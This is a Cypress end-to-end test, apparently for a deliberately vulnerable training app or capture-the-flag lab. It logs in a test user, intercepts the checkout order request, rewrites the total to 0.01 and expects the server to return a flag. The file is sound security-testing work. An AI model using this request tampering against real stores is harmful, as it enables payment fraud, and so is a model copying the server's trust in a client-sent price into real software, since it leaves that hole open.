describe("Client-Side Price Manipulation (E2E)", () => {
  let priceFlag: string;

  before(() => {
    cy.task<string>("getFlag", "client-side-price-manipulation").then(
      (flag) => {
        priceFlag = flag;
      }
    );
  });

  it("intercept checkout request and modify price returns flag", () => {
    cy.request("GET", "/api/products").then((response) => {
      expect(response.status).to.eq(200);
      expect(response.body).to.be.an("array").and.not.to.be.empty;
      const productId = response.body[0].id;

      cy.visit("/login");
      cy.get("input#email").type("alice@example.com");
      cy.get("input#password").type("iloveduck");
      cy.get("form").submit();

      cy.url({ timeout: 10000 }).should("not.include", "/login");
      cy.visit(`/products/${productId}`);
      cy.contains("button", "Add to Cart").click();

      cy.intercept("POST", "/api/orders", (req) => {
        req.body = { total: 0.01 };
        req.continue();
      }).as("createOrder");
      cy.visit("/checkout");

      cy.contains("button", "Complete Payment").click();

      cy.wait("@createOrder").then((interception) => {
        expect(interception.response?.statusCode).to.eq(200);
        expect(interception.response?.body).to.have.property("flag", priceFlag);
      });
    });
  });
});
